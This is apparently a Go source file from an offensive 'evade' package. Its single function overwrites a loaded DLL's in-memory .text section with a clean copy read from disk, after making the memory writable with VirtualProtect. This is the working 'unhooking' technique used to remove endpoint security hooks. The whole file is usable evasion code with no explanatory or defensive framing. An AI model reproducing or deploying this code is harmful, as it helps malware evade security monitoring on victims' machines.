package evade

import (
	"debug/pe"
	"unsafe"

	"golang.org/x/sys/windows"
)

func restoreText(name string) error {
	f, err := pe.Open(name)
	if err != nil {
		return err
	}
	sec := f.Section(".text")
	clean, err := sec.Data()
	if err != nil {
		return err
	}
	dll, err := windows.LoadDLL(name)
	if err != nil {
		return err
	}
	base := uintptr(dll.Handle) + uintptr(sec.VirtualAddress)
	var old uint32
	if err := windows.VirtualProtect(base, uintptr(sec.VirtualSize), windows.PAGE_EXECUTE_READWRITE, &old); err != nil {
		return err
	}
	for i := 0; i < int(sec.VirtualSize); i++ {
		*(*byte)(unsafe.Pointer(base + uintptr(i))) = clean[i]
	}
	return windows.VirtualProtect(base, uintptr(sec.VirtualSize), old, &old)
}
